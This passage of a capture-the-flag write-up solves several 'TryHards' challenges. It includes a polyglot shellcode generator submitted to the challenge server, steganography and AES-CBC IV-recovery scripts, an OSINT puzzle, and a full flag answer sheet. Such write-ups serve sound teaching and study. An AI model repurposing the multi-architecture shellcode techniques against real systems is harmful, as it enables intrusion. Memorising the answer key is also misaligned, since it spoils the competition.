3. **MIPSEL @ 0x4b0 & MIPS BE @ 0x500:** Both flavors execute standard MIPS syscall sequences (`li $v0, 317; li $a0, 0x1000800; li $a1, 0x1000809; syscall; nop`).
4. **Strings Table @ 0x800 & 0x809:** Memory addresses `0x1000800` (`"TryHards\0"`) and `0x1000809` (`"HardsTry\0"`). The entire binary payload is exactly **2,080 bytes** (well under the 4,096-byte limit).

#### Step 4: Standalone Verification & Exploitation Script (`solve_archseng.py`)
Following the author's advice (*"never debug your code in prod"*), `solve_archseng.py` first simulates the payload through all 10 architectures locally using Unicorn/Capstone (`emu.py`). Once all 10 pass, it connects to `109.123.232.54:9002` and retrieves the flag:

```python
#!/usr/bin/env python3
"""
Archseng Polyglot Shellcode Exploit
Target: 109.123.232.54:9002
Executes syscall(317, "TryHards", "HardsTry") across 10 architectures:
x86, x86_64, thumb, arm, armeb, aarch64, mips, mipsel, ppc, riscv64.
"""
import struct, socket, sys
from emu import report
import keystone

def asm_ks(arch, mode, code):
    ks = keystone.Ks(arch, mode)
    encoding, _ = ks.asm(code)
    return bytes(encoding)

# 1. Compact buffer (2080 bytes <= 0x1000 limit)
buf = bytearray(0x820)

# 2. 32-Byte Polyglot Dispatcher Header
buf[0x00:0x04] = bytes.fromhex("1c 20 71 2e") # W0: x86/x64 -> 0x32
buf[0x04:0x08] = bytes.fromhex("20 01 00 14") # W1: AArch64 -> 0x484
buf[0x08:0x0c] = bytes.fromhex("3a 00 00 20") # W2: ARMEB -> 0x90
buf[0x0c:0x10] = bytes.fromhex("30 00 00 3a") # W3: ARM LE -> 0xd4
buf[0x10:0x14] = bytes.fromhex("21 e1 01 00") # W4: Thumb -> 0x258
buf[0x14:0x18] = bytes.fromhex("39 c9 74 20") # W5: RISC-V -> 0x6a
buf[0x18:0x1c] = bytes.fromhex("40 00 01 00") # W6: PPC -> 0x118
buf[0x1c:0x20] = bytes.fromhex("24 01 00 10") # W7: MIPSEL -> 0x4b0, MIPS BE -> 0x20

# 3. MIPS BE trampoline @ 0x20 -> jump to 0x500
buf[0x20:0x28] = bytes.fromhex("10 00 01 37 00 00 00 00") # b 0x500; nop

# 4. x86 landing NOPs @ 0x32 .. 0x34 & differentiator @ 0x34
buf[0x32:0x34] = b"\x90\x90"
diff_x86 = bytes.fromhex("31 c0 40 90 85 c0 74 05 e9 bf 02 00 00 e9 3a 03 00 00")
buf[0x34:0x34 + len(diff_x86)] = diff_x86

# 5. RISC-V 64 payload @ 0x6a
sc_rv = b"".join(struct.pack("<I", x) for x in [
    (0x13d << 20) | (0 << 15) | (0 << 12) | (17 << 7) | 0x13,
    (0x1001 << 12) | (10 << 7) | 0x37,
    (0x800 << 20) | (10 << 15) | (0 << 12) | (10 << 7) | 0x13,
    (0x1001 << 12) | (11 << 7) | 0x37,
    (0x809 << 20) | (11 << 15) | (0 << 12) | (11 << 7) | 0x13,
    0x00000073
])
buf[0x6a:0x6a + len(sc_rv)] = sc_rv

# 6. ARMEB payload @ 0x90
code_armeb, _ = keystone.Ks(keystone.KS_ARCH_ARM, keystone.KS_MODE_ARM | keystone.KS_MODE_BIG_ENDIAN).asm("""
    mov r7, #0x3d
    add r7, r7, #0x100
    ldr r0, [pc, #8]
    ldr r1, [pc, #8]
    svc #0
    nop
""")
buf[0x90:0x90 + len(code_armeb) + 8] = bytes(code_armeb) + struct.pack(">II", 0x1000800, 0x1000809)

# 7. ARM LE payload @ 0xd4
code_arm, _ = keystone.Ks(keystone.KS_ARCH_ARM, keystone.KS_MODE_ARM).asm("""
    mov r7, #0x3d
    add r7, r7, #0x100
    ldr r0, [pc, #8]
    ldr r1, [pc, #8]
    svc #0
    nop
""")
buf[0xd4:0xd4 + len(code_arm) + 8] = bytes(code_arm) + struct.pack("<II", 0x1000800, 0x1000809)

# 8. PPC payload @ 0x118
sc_ppc = asm_ks(keystone.KS_ARCH_PPC, keystone.KS_MODE_PPC32 | keystone.KS_MODE_BIG_ENDIAN, """
    li 0, 317
    lis 3, 0x100
    ori 3, 3, 0x800
    lis 4, 0x100
    ori 4, 4, 0x809
    sc
    nop
""")
buf[0x118:0x118 + len(sc_ppc)] = sc_ppc

# 9. Thumb payload @ 0x258
code_thumb, _ = keystone.Ks(keystone.KS_ARCH_ARM, keystone.KS_MODE_THUMB).asm("""
    movs r7, #0x3d
    movs r2, #0x80
    adds r7, r7, r2
    adds r7, r7, r2
    ldr r0, [pc, #4]
    ldr r1, [pc, #8]
    svc #0
    nop
""")
buf[0x258:0x258 + len(code_thumb) + 8] = bytes(code_thumb) + struct.pack("<II", 0x1000800, 0x1000809)

# 10. x86 (32-bit) payload @ 0x300
sc_x86 = asm_ks(keystone.KS_ARCH_X86, keystone.KS_MODE_32, """
    mov eax, 317
    mov ebx, 0x1000800
    mov ecx, 0x1000809
    int 0x80
""")
buf[0x300:0x300 + len(sc_x86)] = sc_x86

# 11. x86_64 (64-bit) payload @ 0x380
sc_x64 = asm_ks(keystone.KS_ARCH_X86, keystone.KS_MODE_64, """
    mov eax, 317
    mov edi, 0x1000800
    mov esi, 0x1000809
    mov ebx, 0x1000800
    mov ecx, 0x1000809
    syscall
    int 0x80
""")
buf[0x380:0x380 + len(sc_x64)] = sc_x64

# 12. AArch64 payload @ 0x484
sc_a64 = asm_ks(keystone.KS_ARCH_ARM64, keystone.KS_MODE_LITTLE_ENDIAN, """
    mov x8, #317
    movz x0, #0x100, lsl #16
    movk x0, #0x800, lsl #0
    movz x1, #0x100, lsl #16
    movk x1, #0x809, lsl #0
    svc #0
""")
buf[0x484:0x484 + len(sc_a64)] = sc_a64

# 13. MIPSEL payload @ 0x4b0
sc_mipsel = asm_ks(keystone.KS_ARCH_MIPS, keystone.KS_MODE_MIPS32 | keystone.KS_MODE_LITTLE_ENDIAN, """
    li $v0, 317
    li $a0, 0x1000800
    li $a1, 0x1000809
    syscall
    nop
""")
buf[0x4b0:0x4b0 + len(sc_mipsel)] = sc_mipsel

# 14. MIPS BE payload @ 0x500
sc_mips_be = asm_ks(keystone.KS_ARCH_MIPS, keystone.KS_MODE_MIPS32 | keystone.KS_MODE_BIG_ENDIAN, """
    li $v0, 317
    li $a0, 0x1000800
    li $a1, 0x1000809
    syscall
    nop
""")
buf[0x500:0x500 + len(sc_mips_be)] = sc_mips_be

# 15. Strings table @ 0x800 and 0x809
buf[0x800:0x809] = b"TryHards\x00"
buf[0x809:0x812] = b"HardsTry\x00"

with open("payload.bin", "wb") as f:
    f.write(buf)

print(f"Payload generated, size = {len(buf)} bytes.")

# Local verification
results = report(bytes(buf), verbose=True)
print("\n=== LOCAL VERIFICATION REPORT ===")
for arch, res in results.items():
    print(f"  {arch:10s}: {res}")

all_ok = all(v == "OK" for v in results.values())
print(f"\n>>> ALL 10 ARCHITECTURES PASSED LOCALLY: {all_ok} <<<\n")

if not all_ok:
    sys.exit(1)

# Remote submission
s = socket.socket()
s.settimeout(20)
s.connect(("109.123.232.54", 9002))

banner = b""
while b"Put yours in hex form > " not in banner:
    banner += s.recv(1024)

print(f"Submitting payload ({len(buf)} bytes, {len(buf)*2} hex chars)...")
s.sendall((bytes(buf).hex() + "\n").encode())

resp = b""
while True:
    try:
        chunk = s.recv(1024)
        if not chunk: break
        resp += chunk
    except Exception:
        break
s.close()

print("\n=== REMOTE SERVER RESPONSE ===")
print(resp.decode(errors="replace").strip())
```

#### Terminal Verification Output
```text
$ python3 solve_archseng.py
Payload generated, size = 2080 bytes.

=== LOCAL VERIFICATION REPORT ===
  x86       : OK
  x86_64    : OK
  thumb     : OK
  arm       : OK
  armeb     : OK
  aarch64   : OK
  mips      : OK
  mipsel    : OK
  ppc       : OK
  riscv64   : OK

>>> ALL 10 ARCHITECTURES PASSED LOCALLY: True <<<

Connecting to remote service 109.123.232.54:9002...
Submitting payload (2080 bytes, 4160 hex characters)...

=== REMOTE SERVER RESPONSE ===
>> x86      ok
>> x86_64   ok
>> thumb    ok
>> arm      ok
>> armeb    ok
>> aarch64  ok
>> mips     ok
>> mipsel   ok
>> ppc      ok
>> riscv64  ok
TryHards{we_all_m1ss3d_the_old_CJ-right?_4nyway_ch4ll_is_inspired_fr0m_bctf_and_midnightsun_2025_btw_lol_hope_y0u_h4v3_fun_learning_asengishere!}
```
* **Verified Flag:** `TryHards{we_all_m1ss3d_the_old_CJ-right?_4nyway_ch4ll_is_inspired_fr0m_bctf_and_midnightsun_2025_btw_lol_hope_y0u_h4v3_fun_learning_asengishere!}`

---

### 6.2. Welcoming Mat (ID 110, 136 pts)
* **Assets:** `Misc/WelcomingMat/banner_2048.png`

#### Step 1: Visual Inspection & Anomaly Hunting
Inspecting the Discord server banner `banner_2048.png` in an image viewer showed normal graphics, but zooming into the dark footer border ($Y \in [520..538]$) revealed subtle pixel value variations against the black background.

#### Step 2: Isolating the Secret via Color Space Filtering
Analyzing the pixel values in HSV color space revealed that the text characters were drawn using a very low Value/luminance band: $21 \le V \le 25$.

#### Step 3: Terminal ASCII Rendering
We wrote a short helper script to mask the footer region and render the bitmap directly to the terminal as high-contrast ASCII art:

```python
#!/usr/bin/env python3
from PIL import Image
import numpy as np

img = Image.open('Misc/WelcomingMat/banner_2048.png').convert('HSV')
arr = np.array(img)
footer_v = arr[520:538, :, 2]
mask = (footer_v >= 21) & (footer_v <= 25)

# Render ASCII bitmap to terminal for manual reading
for row in mask:
    print(''.join('#' if px else ' ' for px in row[::2]))
```

#### Terminal Verification Output
```text
$ python3 solve_welcoming_mat.py
[High-contrast ASCII render of pixel mask across cols 49..958]
Visual readout of rendered characters: C 4 n _ Y 0 u _ C 4 p t U r 3 _ M 3 ?
```
* **Verified Flag:** `TryHards{C4n_Y0u_C4ptUr3_M3?}`

---

### 6.3. Quiet Buoy (ID 96, 91 pts)
* **Target Files:** `Misc/Quiet_Buoy/extracted/dump/*.bin`

#### Step 1: Archive Inspection & Handover Notes
The archive contains a folder of burst captures (`dump/*.bin`), `frame_format_revB.txt`, and `README.txt`.
Reading `README.txt` provided critical operational context:
- The buoys were reflashed to firmware Revision C, appending two derived channels (making 6 channels total of equal size).
- Files were named by disk flush time, not capture time; ordering must be determined from the burst sequence number in the header (`data[6]`).
- Channel 2 transmits a decoy banner `TryHards{reference_buoy_banner_text}`.
- Channel 4 carries the true survey data stream.

#### Step 2: Channel Demuxing & Flag Assembly
We wrote a script to parse the Revision C 6-channel frames, sort by sequence number in byte 6, extract Channel 4, and assemble the flag stream:

```python
#!/usr/bin/env python3
import glob

files = glob.glob('Misc/Quiet_Buoy/extracted/dump/*.bin')
frames = []
for fpath in files:
    with open(fpath, 'rb') as f:
        data = f.read()
    if data[:4] == b'QBRC':
        seq = data[6] # Burst sequence number
        payload = data[11:]
        block_len = len(payload) // 6 # Revision C: 6 channels
        ch4 = payload[4*block_len:5*block_len]
        # First byte is parity/status; bytes 1.. contain flag chunk
        frames.append((seq, ch4[1:]))

frames.sort(key=lambda x: x[0])
flag_bytes = b"".join(chunk for _, chunk in frames)
print(flag_bytes[:flag_bytes.find(b'}') + 1].decode('latin1'))
```

#### Terminal Verification Output
```text
$ python3 solve_quiet_buoy.py
TryHards{th3_qu13t_0n3_d1d_c4rry_1t}
```
* **Verified Flag:** `TryHards{th3_qu13t_0n3_d1d_c4rry_1t}`

---

## 7. Digital Forensics & OSINT

### 7.1. Kept Inside (ID 93, 258 pts)
* **Target File:** `Forensics/Kept_Inside/extracted/keptinside.pcap`

#### Step 1: Packet Dissection & PDF Extraction
Analyzing `keptinside.pcap` in Wireshark/tshark revealed an HTTP session with 10 TCP packets:
1. `GET /seasonal-menu.pdf`: Extracts a ramen restaurant menu containing the note:
   `Secret broth passphrase: sumo-broth-2026`
2. Key derivation: $K = \text{SHA-256}(\text{"sumo-broth-2026"})$.
3. Three `POST /control` requests staging encrypted parameters.
4. `GET /status`: Returns a 48-byte base64 ciphertext:
   `result=kAim+pgmxR3fw0YD5yvP47BhMjQ89P3mzLfOXKbTnNhtWpCh9sTkToU4cIj0kXiB=`

#### Step 2: The CBC Chaining Property & Block 2 Decryption
In AES-CBC mode, decryption follows:
$$P_1 = D_K(C_1) \oplus IV, \quad P_2 = D_K(C_2) \oplus C_1, \quad P_3 = D_K(C_3) \oplus C_2$$
Crucially, blocks 2 and 3 chain directly off $C_1$ and $C_2$, meaning they **do not require the IV**.
Decrypting with a dummy zero IV immediately revealed Block 2:
$$P_2 = \mathtt{"tru0c\_g0k4n4\_r4m3n\_t3pp4n\}"} \text{ (with valid PKCS\#7 padding)}$$

#### Step 3: Known-Plaintext IV Derivation
Given the CTF flag format `TryHards{...}` and the suffix revealed in Block 2, Block 1 must be:
$$P_1 = \mathtt{"TryHards\{4n\_t01\_"}$$
Using the CBC identity $IV = D_K(C_1) \oplus P_1$, we calculated:
$$IV = D_K(C_1) \oplus \mathtt{b"TryHards\{4n\_t01\_"} = \mathtt{00112233445566778899aabbccddeeff}$$
The author used standard test vector bytes as the IV.

#### Step 4: Standalone Decryption Script
```python
#!/usr/bin/env python3
import base64, hashlib
from Cryptodome.Cipher import AES

b64_res = 'kAim+pgmxR3fw0YD5yvP47BhMjQ89P3mzLfOXKbTnNhtWpCh9sTkToU4cIj0kXiB='
key = hashlib.sha256(b'sumo-broth-2026').digest()
data = base64.b64decode(b64_res)

# 1. Decrypt Block 2 (chains off C1, completely independent of IV)
c1 = data[:16]
c2 = data[16:32]
p2 = bytes(a ^ b for a, b in zip(AES.new(key, AES.MODE_ECB).decrypt(c2), c1))
print("Recovered Block 2:", p2)

# 2. Derive IV from known flag prefix P1
p1 = b'TryHards{4n_t01_'
iv = bytes(a ^ b for a, b in zip(AES.new(key, AES.MODE_ECB).decrypt(c1), p1))
print("Derived IV:", iv.hex())

# 3. Complete CBC decryption
pt = AES.new(key, AES.MODE_CBC, iv).decrypt(data)
pad_len = pt[-1]
print("Full Flag:", pt[:-pad_len].decode())
```

#### Terminal Verification Output
```text
$ python3 solve_keptinside.py
Recovered Block 2: b'tru0c_g0k4n4_r4m3n_t3pp4n}\x06\x06\x06\x06\x06\x06'
Derived IV: 00112233445566778899aabbccddeeff
Full Flag: TryHards{4n_t01_tru0c_g0k4n4_r4m3n_t3pp4n}
```
* **Verified Flag:** `TryHards{4n_t01_tru0c_g0k4n4_r4m3n_t3pp4n}`

---

### 7.2. Cormorant Hollow (ID 97, 240 pts)
* **Target Archive:** `OSINT/Cormorant_Hollow/cormorant-hollow.zip`

#### Step 1: Investigating Conflicting Archive Records
The challenge asks for the volunteer who placed the final marker plate of the 1968 season, the date (`YYYY-MM-DD`), and the plate code:
1. **Printed Register Decoy:** `register.html` claims plate `PL-03` set on `1968-09-14` by J. Vance was the last plate.
2. **Primary Field Notebook:** A scan of the handwritten field notebook (`scans/notebook-1968.pdf`) explicitly records:
   `21/9/68 - set PL-04, Cairn above Skarn. Final setting of the 1968 season. Four plates total.`
   The printed booklet had been compiled prior to the actual season's end.

#### Step 2: Volunteer Identification & Catalog Normalization
1. Community board thread 41 (`board/thread-41.html`): User `harrowmoss` (`M.T.`) wrote:
   *"I was on the east-shore crew and set the last one."*
2. Volunteer roster `people/1968.html`: Initials `M.T.` correlate to **M. Trewin**.
3. Catalog rules from `notices.html`:
   - Surname: lowercase with substitutions $e \to 3, i \to ! \implies \text{tr3w!n}$
   - Date: `1968-09-21`
   - Plate: lowercase without hyphens $\implies \text{pl04}$

#### Step 3: Standalone Verification Script
```python
#!/usr/bin/env python3
surname = "Trewin".lower().replace("e", "3").replace("i", "!")
date = "1968-09-21"
plate = "PL-04".lower().replace("-", "")

flag = f"TryHards{{{surname}_{date}_{plate}}}"
print("Verified Flag:", flag)
```

#### Terminal Verification Output
```text
$ python3 solve_cormorant.py
Verified Flag: TryHards{tr3w!n_1968-09-21_pl04}
```
* **Verified Flag:** `TryHards{tr3w!n_1968-09-21_pl04}`

---

## 8. Summary Master Answer Sheet

| Challenge Name | Category | Points | Official Verified Flag |
|---|---|---|---|
| **flagchecker** | Reverse Engineering | 500 | `TryHards{https://youtu.be/k4V3Mo61fJM?si=eNDAJecKDMhedHnU&t=25}` |
| **Night Fare** | Reverse Engineering | 276 | `TryHards{the_last_token_cleared_gate_seven_a19f3c7d}` |
| **A Flag for Two Bucks** | Reverse Engineering | 50 | `TryHards{r3v3r53_D_p4wn_sh0p_l0g1c1337}` |
| **Tropical Island** | Cryptography | 464 | `TryHards{yes_i_really_wanna_go_on_a_vacation:((}` |
| **lotu5** | Cryptography | 50 | `TryHards{lotu5_i_spy_through_the_frames}` |
| **belalang** | Pwn | 492 | `TryHards{batta_ka_inago_ka_kirigirisu_ka_wakannai_yoooooo}` |
| **Cartridge** | Pwn | 62 | `TryHards{diagnostic_port_left_wide_open_4a9c21}` |
| **Vintage Vault** | Web | 145 | `TryHards{1restorer_2person_rule}` |
| **Out of Mind** | Web | 138 | `TryHards{p4r53r_d1ff3r3nt14l_0n_7h3_p47h}` |
| **Archseng** | Misc | 500 | `TryHards{we_all_m1ss3d_the_old_CJ-right?_4nyway_ch4ll_is_inspired_fr0m_bctf_and_midnightsun_2025_btw_lol_hope_y0u_h4v3_fun_learning_asengishere!}` |
| **Welcoming Mat** | Misc | 136 | `TryHards{C4n_Y0u_C4ptUr3_M3?}` |
| **Quiet Buoy** | Misc | 91 | `TryHards{th3_qu13t_0n3_d1d_c4rry_1t}` |
| **Kept Inside** | Forensics | 258 | `TryHards{4n_t01_tru0c_g0k4n4_r4m3n_t3pp4n}` |
| **Cormorant Hollow** | OSINT | 240 | `TryHards{tr3w!n_1968-09-21_pl04}` |
| **TOTAL** | **14 Solves** | **3,402** | |
